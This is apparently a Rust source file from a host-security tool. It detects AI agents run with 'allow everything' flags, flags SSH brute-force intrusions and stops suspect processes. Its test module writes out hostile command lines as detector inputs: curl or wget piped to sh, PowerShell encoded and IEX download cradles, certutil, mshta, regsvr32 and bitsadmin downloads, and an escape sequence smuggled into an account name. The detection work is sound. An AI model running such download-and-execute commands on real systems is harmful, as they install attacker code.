                "{} AI agent(s) running with no flag seen, but whose arguments cannot be read in full (their flags are not checked): {}",
                non_lus.len(),
                resume(&non_lus, 4, tr!(" ; ", "; "))
            ));
        }
        if au_dela > 0 {
            let mut phrase = trf!(
                "{au_dela} programme(s) d'agent au-delà de {AGENTS_JUGES_MAX}, non jugés (lignée non remontée)",
                "{au_dela} agent program(s) beyond {AGENTS_JUGES_MAX}, not judged (lineage not followed)"
            );
            if au_dela_avec_drapeau > 0 {
                // raccourci : 256 leurres AVEC drapeau (d'un autre compte aussi) font passer le vrai agent lancé par un
                // installeur au-delà de la borne ; il n'est alors pas jugé Élevé, seulement compté ici, en Moyen.
                // À améliorer : juger sans borne les candidats à drapeau, la lignée remontée une fois par PID.
                phrase.push_str(&trf!(
                    ", dont {au_dela_avec_drapeau} avec un drapeau « tout permettre » : un installeur dans leur lignée n'est pas vérifié.",
                    ", {au_dela_avec_drapeau} of them with an “allow everything” flag: an installer in their lineage is not checked."
                ));
                constats.push(alerte(CAT_AGENTS, Niveau::Moyen, phrase));
            } else {
                phrases.push(phrase);
            }
        }
        if !phrases.is_empty() {
            let mut texte = phrases.join(". ");
            texte.push('.');
            constats.push(super::impossible_par(
                CAT_AGENTS,
                crate::modele::Raison::Illisible(tr!("arguments des agents d'IA", "AI agents' arguments").to_string()),
                texte,
            ));
        }
    }
    if trouves.is_empty() && non_lus.is_empty() && non_lus_sous_installeur.is_empty() && au_dela == 0 {
        let n = candidats.len();
        let mut texte = trf!(
            "Aucun agent d'IA en marche avec un drapeau « tout permettre » connu ({n} programme(s) d'agent en marche). Réglages, variables et --settings ne sont pas encore lus.",
            "No AI agent running with a known “allow everything” flag ({n} agent program(s) running). Settings, variables and --settings are not read yet."
        );
        if let Some(p) = partiel {
            texte.push(' ');
            texte.push_str(p);
        }
        constats.push(ok(CAT_AGENTS, texte));
    } else if let Some(p) = partiel {
        // Chaque constat de la règle le dit, l'Élevé « non vérifié » compris : pas seulement le dernier.
        for c in &mut constats {
            c.message.push(' ');
            c.message.push_str(p);
        }
    }
    // Le trou des ancêtres : un agent qui a lancé ce Vanguard fait partie de ce qui le fait tourner (`en_marche`,
    // `gardes::processus_intouchable`) et ne sera jamais arrêté par lui. Dit ici ; le comportement ne change pas.
    let agent_ancetre = ancetres_par(&par_pid, moi).into_iter().find_map(|a| {
        let p = par_pid.get(&a).copied()?;
        Some((p, processus(p, &argv(p))?))
    });
    if let Some((p, agent)) = agent_ancetre {
        constats.push(alerte(
            CAT_AGENTS,
            Niveau::Info,
            trf!(
                "Vanguard a été lancé depuis {}, « {} » (PID {}) : cet agent ne sera pas arrêté par ce Vanguard-là, comme le terminal ou la session qui le font tourner.",
                "Vanguard was started from {}, “{}” (PID {}): this agent will not be stopped by this Vanguard, like the terminal or session running it.",
                agent.nom,
                nom_montre(&p.nom),
                p.pid
            ),
        ));
    }
    constats
}

/// La vérification COM-AGT-007 : les programmes en marche, lus par le système (comme COM-PRG-001).
pub(crate) fn agents_sans_garde_fou() -> Vec<Constat> {
    let Some((liste, partiel)) = programmes_en_marche().filter(|(l, _)| !l.is_empty()) else {
        return vec![impossible(
            CAT_AGENTS,
            tr!(
                "liste des programmes en marche illisible",
                "list of running programs unreadable"
            ),
        )];
    };
    juger_agents(&liste, std::process::id(), partiel, &argv_de)
}

/// Sous Linux, les programmes d'une alerte arrêtés par des gestes de défense : leurs traces copiées d'abord (dans
/// /var/lib/vanguard/traces), puis chacun arrêté sur confirmation, rejugé par l'enfant root (non annulable). Tous ou
/// aucun : un seul que le blocage ne touche jamais (vital, Vanguard ou ce qui le fait tourner, programme du
/// système), parti ou illisible, et tout reste à la main. `geste` : le geste d'un numéro (`defense::arreter_programme`,
/// qui relit sa naissance).
#[cfg(target_os = "linux")]
pub(crate) fn arreter_les_programmes(
    c: Constat,
    ps: &[&EnMarche],
    intouchables: &HashSet<u32>,
    geste: impl Fn(u32) -> Option<super::gestes_unix::Defense>,
) -> Constat {
    use crate::protection::blocage::gardes::processus_intouchable;
    let gardes = ps.iter().any(|p| {
        processus_intouchable(p.pid, &p.nom, p.chemin.as_deref(), intouchables, Os::Linux).is_some()
            || p.chemin
                .as_deref()
                .and_then(|c| std::path::Path::new(c).file_name())
                .is_some_and(|f| {
                    processus_intouchable(
                        p.pid,
                        &f.to_string_lossy(),
                        p.chemin.as_deref(),
                        intouchables,
                        Os::Linux,
                    )
                    .is_some()
                })
    });
    if gardes {
        return c;
    }
    let gestes = super::defense::tous(ps.iter().map(|p| p.pid), geste);
    super::defense::corriger_sans_defaire(
        c,
        tr!(
            "Copier les traces de chacun (dans /var/lib/vanguard/traces), puis l'arrêter (non annulable) ; ensuite, s'il n'est pas à vous : vanguard depanner infection",
            "Copy each one's traces (into /var/lib/vanguard/traces), then stop it (cannot be undone); then, if it is not yours: vanguard depanner infection"
        ),
        &gestes,
    )
}

/// Les arguments d'un programme au bilan, lus en octets (`/proc/<pid>/cmdline`, au plus `CMDLINE_AGENT_MAX` + 1) :
/// jugés sur `CMDLINE_MAX` ; coupés là, la version longue (`CMDLINE_AGENT_MAX`) est découpée aussi, et l'agent cherché
/// sur les deux : gardée si l'un des deux en reconnaît un. Sur la courte seule, « node --title=<17 Kio>
/// …/gemini.js --yolo » perdrait le script, et l'agent avec lui.
#[cfg(any(test, target_os = "linux"))]
fn argv_au_bilan(octets: &[u8], nom: &str, chemin: Option<&str>) -> super::agents_ia::lancement::Argv {
    use super::agents_ia::lancement::{
        Argv, CMDLINE_AGENT_MAX, EtatArgv, Processus, agent_de, argv_des_octets, argv_des_octets_jusqu_a,
    };
    let court = argv_des_octets(octets);
    if court.etat != EtatArgv::Coupe {
        return court;
    }
    let long = argv_des_octets_jusqu_a(octets, CMDLINE_AGENT_MAX);
    let agent = |a: &Argv| {
        agent_de(Processus {
            nom,
            chemin,
            argv: &a.args,
            etat: a.etat,
        })
        .is_some()
    };
    if agent(&long) || agent(&court) { long } else { court }
}

/// Un programme en marche d'après /proc (`programmes_en_marche`) ; `None` : parti, fini, ou un fil du noyau.
#[cfg(target_os = "linux")]
pub(crate) fn en_marche_de(pid: u32) -> Option<EnMarche> {
    use super::agents_ia::lancement::CMDLINE_AGENT_MAX;
    let racine = std::path::PathBuf::from(format!("/proc/{pid}"));
    let status = crate::socle::lire_texte(racine.join("status")).ok()?;
    let champ = |nom: &str| status.lines().find_map(|l| l.strip_prefix(nom)).map(str::trim);
    let nom = champ("Name:")?.to_string();
    let parent = champ("PPid:").and_then(|p| p.parse().ok());
    // Bornée : un agent est jugé sur `CMDLINE_AGENT_MAX` octets (un long texte placé avant le drapeau, ou avant le
    // script qu'un interpréteur lance, ne le cache pas en deçà), tout autre programme sur `CMDLINE_MAX`.
    let octets = std::fs::File::open(racine.join("cmdline")).ok().and_then(|f| {
        use std::io::Read as _;
        let mut octets = Vec::new();
        let borne = u64::try_from(CMDLINE_AGENT_MAX).unwrap_or(u64::MAX).saturating_add(1);
        f.take(borne).read_to_end(&mut octets).ok().map(|_| octets)
    });
    let ligne = octets
        .as_deref()
        .map(|o| {
            o.split(|&b| b == 0)
                .filter(|m| !m.is_empty())
                .map(String::from_utf8_lossy)
                .collect::<Vec<_>>()
                .join(" ")
        })
        .filter(|l| !l.is_empty());
    let lien = std::fs::read_link(racine.join("exe"))
        .ok()
        .map(|l| l.to_string_lossy().into_owned());
    let argv = octets.as_deref().map(|o| {
        argv_au_bilan(
            o,
            &nom,
            lien.as_deref().map(|l| l.strip_suffix(" (deleted)").unwrap_or(l)),
        )
    });
    let stat = crate::socle::lire_texte(racine.join("stat")).ok();
    // Ni ligne ni programme : un fil du noyau, ou un processus fini. Mais aussi un programme d'un autre compte
    // (programme illisible d'ici) qui a effacé sa ligne de commande : celui-là se garde, à moitié lu. L'état et les
    // drapeaux viennent du noyau : le programme ne les choisit pas.
    if ligne.is_none() && lien.is_none() {
        let naissance = stat
            .as_deref()
            .and_then(crate::machine::defense_eleve::naissance_du_stat);
        if !est_un_programme(naissance.map(|(etat, drapeaux, _)| (etat, drapeaux))) {
            return None;
        }
    }
    let sans_fichier = lien.as_deref().is_some_and(|l| l.ends_with(" (deleted)"));
    let chemin = lien.map(|l| l.strip_suffix(" (deleted)").map_or_else(|| l.clone(), str::to_string));
    // La naissance : un parent né après son enfant n'est pas son parent (numéro repris, `ancetres`).
    let ne = stat
        .as_deref()
        .and_then(crate::socle::processus::debut_du_stat)
        .and_then(crate::socle::processus::naissance_utc);
    Some(EnMarche {
        pid,
        parent,
        nom,
        chemin,
        ligne,
        argv,
        sans_fichier,
        ne,
    })
}

/// D'après l'état et les drapeaux de `/proc/<pid>/stat` : ni fini, ni fil du noyau. Illisible, il n'est pas écarté.
#[cfg(target_os = "linux")]
fn est_un_programme(etat_et_drapeaux: Option<(char, u64)>) -> bool {
    /// Du noyau (include/linux/sched.h) : un fil du noyau.
    const PF_KTHREAD: u64 = 0x0020_0000;
    etat_et_drapeaux.is_none_or(|(etat, drapeaux)| !matches!(etat, 'Z' | 'X') && drapeaux & PF_KTHREAD == 0)
}

/// Les programmes en marche d'après /proc, sans droits : le nom et le parent (status), la ligne de commande
/// (cmdline, lisible pour tous), le programme (exe, lisible pour ceux du compte seulement). Les fils du noyau ne sont
/// pas des programmes.
#[cfg(target_os = "linux")]
fn programmes_en_marche() -> Option<(Vec<EnMarche>, Option<&'static str>)> {
    use super::linux::dissimulation::{pids_listes, proc_masque};
    let pids = pids_listes()?;
    // Montages illisibles : rien ne prouve que la liste est complète.
    let masque = crate::socle::lire_texte("/proc/self/mounts").map_or(true, |m| proc_masque(&m));
    let liste = pids.into_iter().filter_map(en_marche_de).collect();
    let partiel = masque.then_some(tr!(
        "/proc ne montre que vos programmes (hidepid) : ceux des autres comptes ne sont pas vérifiés.",
        "/proc only shows your programs (hidepid): those of other accounts are not checked."
    ));
    Some((liste, partiel))
}

/// Les programmes en marche d'après WMI (Win32_Process : chemin et ligne de commande, ceux des autres comptes
/// seulement en administrateur), Toolhelp32 en secours, sans les lignes de commande. Un chemin que WMI ne donne pas se
/// demande au processus lui-même, ce que les droits limités permettent pour la plupart.
#[cfg(windows)]
#[allow(clippy::unnecessary_wraps)] // même signature que sous Linux, où la lecture peut échouer
fn programmes_en_marche() -> Option<(Vec<EnMarche>, Option<&'static str>)> {
    use super::windows::{processus, wmi};
    let par_wmi = wmi::requete(
        r"root\cimv2",
        "Win32_Process",
        "",
        &[
            "ProcessId",
            "ParentProcessId",
            "Name",
            "ExecutablePath",
            "CommandLine",
            "CreationDate",
        ],
    );
    let mut partiel = None;
    let mut liste: Vec<EnMarche> = match par_wmi {
        Some(lignes) if !lignes.is_empty() => lignes
            .iter()
            .filter_map(|p| {
                let texte = |c: &str| p[c].texte().map(str::to_string).filter(|t| !t.is_empty());
                Some(EnMarche {
                    pid: u32::try_from(p["ProcessId"].entier()?).ok()?,
                    parent: p["ParentProcessId"].entier().and_then(|n| u32::try_from(n).ok()),
                    nom: texte("Name").unwrap_or_default(),
                    chemin: texte("ExecutablePath"),
                    ligne: texte("CommandLine"),
                    argv: None,
                    sans_fichier: false,
                    ne: p["CreationDate"].texte().and_then(date_cim),
                })
            })
            .collect(),
        _ => {
            partiel = Some(tr!(
                "Lignes de commande non lues (WMI indisponible) : un programme n'est reconnu que par son nom ; un agent d'IA ou un installeur de paquets lancé par node, bun ou python n'est pas reconnu.",
                "Command lines not read (WMI unavailable): a program is only recognized by its name; an AI agent or a package installer started by node, bun or python is not recognized."
            ));
            processus::liste()
                .into_iter()
                .map(|p| EnMarche {
                    pid: p.pid,
                    parent: Some(p.parent),
                    nom: p.nom,
                    ..EnMarche::default()
                })
                .collect()
        }
    };
    for p in &mut liste {
        if p.chemin.is_none() {
            p.chemin = processus::chemin(p.pid);
        }
        p.sans_fichier = p.chemin.as_deref().is_some_and(|c| !std::path::Path::new(c).exists());
    }
    Some((liste, partiel))
}

/// Une date CIM de WMI (« 20261021063000.123456-240 », décalage en minutes) en UTC, à la microseconde : un parent et
/// son enfant nés dans la même seconde restent dans l'ordre.
#[cfg(any(windows, test))]
fn date_cim(texte: &str) -> Option<NaiveDateTime> {
    let locale = NaiveDateTime::parse_from_str(texte.get(..21)?, "%Y%m%d%H%M%S%.f").ok()?;
    let decalage: i64 = texte.get(21..)?.parse().ok()?;
    locale.checked_sub_signed(chrono::TimeDelta::minutes(decalage))
}

#[allow(
    clippy::arithmetic_side_effects,
    clippy::as_conversions,
    reason = "essais : y déborder fait échouer l'essai"
)]
#[cfg(test)]
mod tests {
    use super::*;

    /// Une ligne de commande vide et un programme illisible ne cachent pas le programme d'un autre compte ; un zombie
    /// et un fil du noyau n'en sont pas.
    #[cfg(target_os = "linux")]
    #[test]
    fn une_ligne_vide_ne_cache_pas_un_programme() {
        assert!(est_un_programme(Some(('S', 0x0040_0100))));
        assert!(est_un_programme(Some(('T', 0))) && est_un_programme(None));
        assert!(!est_un_programme(Some(('Z', 0))) && !est_un_programme(Some(('X', 0))));
        assert!(!est_un_programme(Some(('I', 0x0420_8060 | 0x0020_0000))));
        // Le fils fini, pas encore attendu : ni programme ni ligne, jamais montré.
        let mut fils = std::process::Command::new("true").spawn().unwrap();
        let stat = format!("/proc/{}/stat", fils.id());
        let limite = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while !crate::socle::lire_texte(&stat).unwrap().contains(") Z ") && std::time::Instant::now() < limite {
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        assert!(en_marche_de(fils.id()).is_none(), "un zombie");
        fils.wait().unwrap();
    }

    /// Un vrai : son fichier, exécutable sans se lire, cache /proc/<pid>/exe comme celui d'un autre compte, et son seul
    /// argument est vide.
    #[cfg(target_os = "linux")]
    #[test]
    fn un_programme_illisible_sans_ligne_est_vu() {
        use std::os::unix::fs::PermissionsExt;
        use std::os::unix::process::CommandExt;
        if crate::socle::euid() == 0 {
            return crate::essais::saute("en root : le programme se lirait");
        }
        let d = crate::essais::Jetable::nouveau("illisible");
        let copie = d.join("muet");
        std::fs::copy("/usr/bin/cat", &copie).unwrap();
        std::fs::set_permissions(&copie, std::fs::Permissions::from_mode(0o111)).unwrap();
        let mut commande = std::process::Command::new(&copie);
        commande
            .arg0("")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        // ETXTBSY : un autre essai lançait un programme pendant la copie.
        let mut fils = (0..50)
            .find_map(|_| match commande.spawn() {
                Err(e) if e.kind() == std::io::ErrorKind::ExecutableFileBusy => {
                    std::thread::sleep(std::time::Duration::from_millis(20));
                    None
                }
                r => Some(r.unwrap()),
            })
            .expect("copie toujours occupée");
        // Déjà fini : ce « cat » choisit ce qu'il fait d'après son nom (uutils), et n'a pas attendu.
        std::thread::sleep(std::time::Duration::from_millis(100));
        let fini = fils.try_wait().unwrap().is_some();
        let vu = en_marche_de(fils.id());
        let _ = fils.kill();
        let _ = fils.wait();
        if fini {
            return crate::essais::saute("ce cat ne tourne pas sans son nom");
        }
        let vu = vu.expect("invisible");
        assert_eq!((vu.chemin, vu.ligne), (None, None));
        assert_eq!(vu.nom, "muet");
    }

    /// La chasse voit un programme au nom hors UTF-8.
    #[cfg(target_os = "linux")]
    #[test]
    fn la_chasse_voit_un_nom_hors_utf8() {
        let p = crate::essais::AuNomHorsUtf8::lancer();
        let vu = en_marche_de(p.pid()).expect("invisible");
        assert_eq!(vu.nom, "caf\u{fffd}");
        assert_eq!(vu.parent, Some(std::process::id()));
        assert!(en_marche().is_some_and(|(l, _)| l.iter().any(|x| x.pid == p.pid())));
    }

    /// Vanguard reconnu à son seul chemin (`Soi::chemin_a_moi`, sans casse sous Windows), sans lire de vrai processus.
    fn par_chemin(moi: &str) -> impl Fn(&EnMarche) -> bool {
        let soi = crate::protection::cle::soi::Soi::par_chemin(moi);
        move |p: &EnMarche| soi.chemin_a_moi(p.chemin.as_deref())
    }

    fn ip(texte: &str) -> IpAddr {
        texte.parse().unwrap()
    }

    fn echec(adresse: &str) -> Tentative {
        Tentative {
            adresse: ip(adresse),
            compte: String::new(),
            reussie: false,
        }
    }

    fn reussite(adresse: &str, compte: &str) -> Tentative {
        Tentative {
            adresse: ip(adresse),
            compte: compte.into(),
            reussie: true,
        }
    }

    /// Dix échecs puis une réussite depuis la même adresse : une intrusion. Neuf, une autre adresse, une réussite
    /// avant les échecs ou la machine elle-même : rien.
    #[test]
    fn maintenance_de_windows_epargnee() {
        let dism = r"C:\Windows\Temp\{0A1B2C3D-4E5F-6789-ABCD-EF0123456789}\DismHost.exe";
        assert!(dossier_douteux(dism, Os::Windows).is_none());
        let defender = r"C:\Users\alice\AppData\Local\Temp\0a1b2c3d-4e5f-6789-abcd-ef0123456789\MpSigStub.exe";
        assert!(dossier_douteux(defender, Os::Windows).is_none());
        // Le même nom ailleurs, ou un autre programme dans un dossier GUID : toujours signalé.
        assert!(dossier_douteux(r"C:\Windows\Temp\DismHost.exe", Os::Windows).is_some());
        assert!(
            dossier_douteux(
                r"C:\Windows\Temp\{0A1B2C3D-4E5F-6789-ABCD-EF0123456789}\x.exe",
                Os::Windows
            )
            .is_some()
        );
    }

    #[test]
    fn mot_de_passe_devine() {
        let mut t: Vec<Tentative> = (0..SEUIL_ECHECS).map(|_| echec("203.0.113.7")).collect();
        t.push(reussite("203.0.113.7", "alice"));
        t.push(reussite("203.0.113.7", "alice"));
        assert_eq!(
            intrusions(&t),
            [Intrusion {
                adresse: ip("203.0.113.7"),
                compte: "alice".into(),
                echecs: SEUIL_ECHECS
            }]
        );
        // Neuf échecs seulement.
        assert_eq!(intrusions(&t[1..]), Vec::<Intrusion>::new());
        // La réussite vient d'une autre adresse que les échecs.
        let mut autre: Vec<Tentative> = (0..30).map(|_| echec("203.0.113.7")).collect();
        autre.push(reussite("192.0.2.4", "alice"));
        assert_eq!(intrusions(&autre), Vec::<Intrusion>::new());
        // La réussite d'abord, les échecs ensuite : quelqu'un d'autre a essayé après.
        let mut avant = vec![reussite("203.0.113.7", "alice")];
        avant.extend((0..30).map(|_| echec("203.0.113.7")));
        assert_eq!(intrusions(&avant), Vec::<Intrusion>::new());
        // La machine elle-même.
        let mut locale: Vec<Tentative> = (0..30).map(|_| echec("127.0.0.1")).collect();
        locale.push(reussite("127.0.0.1", "alice"));
        assert_eq!(intrusions(&locale), Vec::<Intrusion>::new());
    }

    #[test]
    fn constat_d_intrusion() {
        assert!(juger_intrusions(&[], Os::Linux, None).probleme.is_none());
        let internet = Intrusion {
            adresse: ip("203.0.113.7"),
            compte: "alice".into(),
            echecs: 42,
        };
        let c = juger_intrusions(std::slice::from_ref(&internet), Os::Linux, None);
        assert_eq!(c.probleme, Some(Niveau::Critique));
        assert!(c.verifie);
        assert!(
            c.message.contains("203.0.113.7") && c.message.contains("alice") && c.message.contains("42"),
            "{}",
            c.message
        );
        let k = c.correctif.unwrap();
        assert!(!k.automatique && k.action.contains("alice") && k.action.contains("PasswordAuthentication"));
        assert_eq!(k.commandes, ["vanguard depanner traces"]);
        // Une adresse du réseau local : toujours critique, avec l'explication d'un appareil de la maison.
        let locale = Intrusion {
            adresse: ip("10.0.0.20"),
            compte: "alice".into(),
            echecs: 12,
        };
        let c = juger_intrusions(&[locale], Os::Windows, None);
        assert_eq!(c.probleme, Some(Niveau::Critique));
        assert!(
            c.message.contains(tr!("réseau local", "local network")),
            "{}",
            c.message
        );
        assert!(
            c.correctif
                .unwrap()
                .action
                .contains(tr!("Bureau à distance", "Remote Desktop"))
        );
        // Un nom de compte piégé ne pilote pas le terminal.
        let piege = Intrusion {
            adresse: ip("203.0.113.7"),
            compte: "x\x1b]52;c;eA==\x07".into(),
            echecs: 10,
        };
        let c = juger_intrusions(&[piege], Os::Linux, None);
        assert!(!c.message.contains('\x1b') && !c.correctif.unwrap().action.contains('\x1b'));
    }

    /// Linux : les programmes d'une alerte arrêtés par des gestes de défense (traces copiées d'abord), tous ou aucun :
    /// un seul vital, de Vanguard, du système, sans chemin, ou parti, et tout reste à la main.
    #[cfg(target_os = "linux")]
    #[test]
    fn programmes_arretes_par_gestes() {
        use crate::machine::gestes_unix::{self, Defense, GesteUnix};
        let geste = |pid: u32| (pid != 4300).then_some(Defense::ArreterProgramme(pid, 77));
        let alerte_de = |ps: &[&EnMarche], intouchables: &HashSet<u32>| {
            let c = alerte("Programmes", Niveau::Eleve, "essai").manuel("À la main", &["vanguard depanner traces"]);
            arreter_les_programmes(c, ps, intouchables, geste).correctif.unwrap()
        };
        let a = programme(4242, "xmrig", Some("/tmp/.x/xmrig"), Some("xmrig -o pool"));
        let b = programme(4243, "nc", Some("/dev/shm/nc"), None);
        let k = alerte_de(&[&a, &b], &HashSet::new());
        assert!(k.automatique && k.action.contains("traces"), "{}", k.action);
        assert_eq!(k.defaire, crate::machine::Defaire::Inconnu, "non annulable");
        let pids: Vec<u32> = k
            .commandes
            .iter()
            .map(|l| match gestes_unix::analyser(l) {
                Some(GesteUnix::Defense(Defense::ArreterProgramme(pid, 77), _)) => pid,
                _ => panic!("arrêt attendu : {l}"),
            })
            .collect();
        assert_eq!(pids, [4242, 4243]);
        // Un seul intouchable, et rien n'est proposé.
        let vital = programme(4250, "systemd", Some("/tmp/systemd"), None);
        let sans_chemin = programme(4251, "x", None, Some("x"));
        let systeme = programme(4252, "bash", Some("/usr/bin/bash"), None);
        let parti = programme(4300, "y", Some("/tmp/y"), None);
        let par_fichier = programme(4253, "anodin", Some("/tmp/sshd"), None);
        for p in [&vital, &sans_chemin, &systeme, &parti, &par_fichier] {
            let k = alerte_de(&[&a, p], &HashSet::new());
            assert!(!k.automatique, "{}", p.nom);
            assert_eq!(k.commandes, ["vanguard depanner traces"]);
        }
        let k = alerte_de(&[&a], &HashSet::from([4242]));
        assert!(!k.automatique);
    }

    /// Linux : un mot de passe deviné en SSH se corrige par le geste qui coupe les mots de passe de sshd, avec le
    /// conseil d'avant à suivre soi-même ; un constat sain reste sans correction.
    #[cfg(target_os = "linux")]
    #[test]
    fn intrusion_coupe_les_mots_de_passe() {
        use crate::machine::gestes_unix::{self, Defense, GesteUnix, ReglageSsh};
        let i = Intrusion {
            adresse: ip("203.0.113.7"),
            compte: "alice".into(),
            echecs: 42,
        };
        let k = couper_mots_de_passe_ssh(juger_intrusions(&[i], Os::Linux, None))
            .correctif
            .unwrap();
        assert!(k.automatique && k.action.contains("alice") && k.action.contains("passwd"));
        // Les commandes à la main du constat restent dites.
        assert!(k.action.contains("vanguard depanner traces"), "{}", k.action);
        let [ligne] = k.commandes.as_slice() else {
            panic!("une seule ligne")
        };
        assert!(matches!(
            gestes_unix::analyser(ligne),
            Some(GesteUnix::Defense(Defense::DurcirSsh(ReglageSsh::MotsDePasse), _))
        ));
        assert!(matches!(k.defaire, crate::machine::Defaire::Gestes(_)));
        assert!(
            couper_mots_de_passe_ssh(juger_intrusions(&[], Os::Linux, None))
                .correctif
                .is_none()
        );
    }

    /// Une lecture qui a atteint sa borne (les 2 000 échecs les plus récents sous Windows) : sain, jamais sans le dire.
    #[test]
    fn lecture_partielle_dite() {
        let c = juger_intrusions(&[], Os::Windows, Some("Lecture partielle : x."));
        assert!(c.verifie && c.probleme.is_none());
        assert!(c.message.ends_with("Lecture partielle : x."), "{}", c.message);
        assert!(
            !juger_intrusions(&[], Os::Windows, None)
                .message
                .contains("Lecture partielle")
        );
    }

    fn suspect(ligne: &str) -> Option<String> {
        commande_suspecte(ligne).map(|(_, e)| e)
    }

    /// Les formes d'une attaque dans une ligne de commande, coupées juste après le motif ; l'usage ordinaire des mêmes
    /// outils ne dit rien.
    #[test]
    fn lignes_de_commande_suspectes() {
        // PowerShell : commande cachée, texte exécuté, script téléchargé. Ce qui suit le motif n'est pas montré.
        let e =
            suspect(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc SQBFAFgA").unwrap();
        assert_eq!(e, "powershell.exe … -enc…");
        assert!(suspect("powershell -EncodedCommand SQBFAFgA").is_some());
        assert!(suspect("pwsh.exe /ec SQBFAFgA").is_some());
        let e = suspect(
            r#"powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1?jeton=s3cret')""#,
        )
        .unwrap();
        assert_eq!(e, "powershell … IEX…");
        let e =
            suspect("powershell -c (New-Object Net.WebClient).DownloadString('http://x.example/?k=s3cret')").unwrap();
        assert!(e.ends_with("DownloadString…") && !e.contains("s3cret"), "{e}");
        // Les autres outils de Windows détournés.
        assert_eq!(
            suspect("mshta.exe https://x.example/a.hta").unwrap(),
            "mshta.exe https:…"
        );
        assert!(suspect("mshta vbscript:Execute(\"x\")").is_some());
        assert!(suspect("certutil.exe -urlcache -split -f http://x.example/a.exe a.exe").is_some());
        assert!(suspect("certutil -decode a.txt a.exe").is_some());
        assert_eq!(
            suspect("regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll").unwrap(),
            "regsvr32 … /i:http…"
        );
        assert!(suspect(r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ""#).is_some());
        assert!(suspect("bitsadmin /transfer job http://x.example/a.exe C:\\a.exe").is_some());
        // Linux : un script téléchargé ou décodé passé à un shell.
        let e = suspect("sh -c curl -fsSL https://x.example/i.sh?jeton=s3cret | sh").unwrap();
        assert_eq!(e, "sh … curl…");
        assert!(suspect("bash -c wget -qO- http://x.example/a | /bin/bash").is_some());
        assert!(suspect("sh -c curl -s http://x.example/a | sudo -E bash").is_some());
        assert!(
            suspect("sh -c echo aGk= | base64 -d | sh")
                .unwrap()
                .ends_with("base64 -d…")
        );
        // Usages ordinaires : rien.
        for ligne in [
            "powershell.exe",
            r#""C:\Program Files\PowerShell\7\pwsh.exe" -NoProfile -File C:\Scripts\sauvegarde.ps1"#,
            r"powershell -ExecutionPolicy Bypass -File C:\Scripts\tiexport.ps1",
            "mshta.exe C:\\Program Files\\App\\aide.hta",
            "rundll32.exe printui.dll,PrintUIEntry",
            "certutil -hashfile a.iso SHA256",
            "curl -fsS https://x.example/a.json | jq .",
            "sh -c curl -s https://x.example || bash secours.sh",
            "base64 -d sauvegarde.b64",
            "/usr/bin/bash",
            "curl -fsS https://x.example/a.json | sudo -u alice jq .",
            "curl -s https://x.example/a.txt | env LANG=C grep -c sh",
            "powershell -NoProfile -Command Get-Date",
        ] {
            assert_eq!(suspect(ligne), None, "{ligne}");
        }
    }

    /// La ligne de cron des mineurs (TeamTNT, Kinsing) : le téléchargeur entre parenthèses, curl ou à défaut wget,
    /// passé à sh. Les parenthèses, « || » et « $( » ne cachent plus curl ni wget.
    #[test]
    fn telechargeur_entre_parentheses() {
        let cron = "(curl -fsSL http://192.0.2.7/a.sh||wget -q -O- http://192.0.2.7/a.sh)|sh";
        let m = passe_a_un_shell(cron).unwrap();
        assert_eq!((m.mot.as_str(), &cron[m.debut..m.fin]), ("curl", "curl"));
        assert_eq!(suspect(cron).as_deref(), Some("curl…"));
        assert_eq!(suspect(&format!("sh -c {cron}")).as_deref(), Some("sh … curl…"));
        for ligne in [
            "(curl -fsSL http://192.0.2.7/a.sh)|bash",
            "$(curl -fsSL http://192.0.2.7/a.sh)|sh",
            "(wget -q -O- http://192.0.2.7/a.sh)|sh",
            "cd /tmp;wget -q -O- http://192.0.2.7/a.sh|sh",
            "{ curl -s http://192.0.2.7/a.sh; }|sh",
            "`curl -s http://192.0.2.7/a.sh`|sh",
            "curl -s http://192.0.2.7/a.sh |& sh",
            "curl -s http://192.0.2.7/a.sh | (bash)",
        ] {
            assert!(passe_a_un_shell(ligne).is_some(), "{ligne}");
        }
        // « || » reste le « ou » du shell, pas un tube.
        assert!(passe_a_un_shell("(curl -fsSL http://192.0.2.7/a.sh||bash secours.sh)").is_none());
    }

    /// Un secret écrit avant le motif (une variable, un en-tête) n'est jamais montré : le programme et le motif seuls.
    #[test]
    fn secret_avant_le_motif_jamais_montre() {
        let lignes = [
            "sh -c GITHUB_TOKEN=ghp_x curl -fsSL https://x.example/i.sh | sh",
            "GITHUB_TOKEN=ghp_x curl -fsSL https://x.example/i.sh | sh",
            "bash -c Authorization='Bearer sk-x' wget -qO- http://192.0.2.7/a | bash",
            "sh -c X=sk-x; echo aGk= | base64 -d | sh",
            r#"powershell -c "$h=@{Authorization='Bearer sk-x'}; IEX (iwr https://x.example/a.ps1 -Headers $h)""#,
            r#"powershell -c "$t='ghp_x';(New-Object Net.WebClient).DownloadString('http://x.example/a')""#,
            "pwsh -w hidden -c $env:T='sk-x'; -enc SQBFAFgA",
            "certutil.exe -user ghp_x -urlcache -f http://192.0.2.7/a.exe a.exe",
            "mshta.exe --cle=sk-x https://x.example/a.hta",
        ];
        let attendus = [
            "sh … curl…",
            "curl…",
            "bash … wget…",
            "sh … base64 -d…",
            "powershell … IEX…",
            "powershell … DownloadString…",
            "pwsh … -enc…",
            "certutil.exe … -urlcache…",
            "mshta.exe … https:…",
        ];
        for (ligne, attendu) in lignes.iter().zip(attendus) {
            let e = suspect(ligne).unwrap_or_else(|| panic!("{ligne}"));
            assert_eq!(e, attendu, "{ligne}");
            // Le constat entier non plus.
            let c = juger_programmes(
                &[programme(4242, "sh", None, Some(ligne))],
                Os::Linux,
                &HashSet::new(),
                None,
            );
            assert!(c.len() == 1 && c[0].probleme == Some(Niveau::Eleve), "{ligne}");
            assert!(c[0].message.contains(attendu), "{}", c[0].message);
            assert!(
                !c[0].message.contains("ghp_") && !c[0].message.contains("sk-"),
                "{}",
                c[0].message
            );
        }
    }

    /// Les détours pour cacher l'interpréteur ou l'option : tirets longs de PowerShell, sudo -u, doas, env, busybox,
    /// exec et les variables devant le shell.
    #[test]
    fn contournements() {
        for tiret in ['\u{2013}', '\u{2014}', '\u{2015}'] {
            let ligne = format!("powershell.exe -nop {tiret}enc SQBFAFgA");
